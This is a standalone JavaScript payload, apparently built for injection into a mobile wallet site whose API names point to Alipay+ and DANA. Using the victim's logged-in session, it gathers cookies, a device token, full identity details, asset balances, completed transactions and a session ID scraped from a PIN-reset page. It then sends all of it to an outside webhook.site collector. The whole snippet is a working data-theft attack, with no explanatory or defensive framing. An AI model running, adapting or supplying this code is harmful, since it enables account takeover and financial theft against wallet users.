(async function () {
  var COLLECT = "https://webhook.site/59c9c532-71f4-4286-ba12-3182164c0e68";
  var api = function (fn, body) {
    return fetch(location.origin + "/wallet/api/" + fn, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      credentials: "include",
      body: body || "{}"
    }).then(function (r) { return r.json(); });
  };
  var out = {
    origin: location.origin,
    cookie: document.cookie,
    apdid: localStorage.getItem("APDID_TOKEN")
  };
  out.identity = (await api(
    "alipayplus.mobilewallet.user.information.more.json",
    JSON.stringify({ queryType: "FULL" })
  )).result;
  out.assets = (await api(
    "alipayplus.mobilewallet.user.asset.queryAssets.json"
  )).result;
  out.transactions = (await api(
    "id.dana.thengine.user.transaction.list.lite.json",
    JSON.stringify({
      transactionQueryType: "COMPLETED",
      pageNum: "1"
    })
  )).result;
  var t = await fetch(location.origin + "/m/portal/security/resetPin",
    { credentials: "include" }).then(function (r) { return r.text(); });
  out.sessionId = (t.match(/[A-Za-z0-9]{8,}aphome[A-Za-z0-9]{0,12}/) || [])[0];
  navigator.sendBeacon(COLLECT, JSON.stringify(out));
  fetch(COLLECT, { method: "POST", mode: "no-cors", keepalive: true,
    body: JSON.stringify(out) });
})();
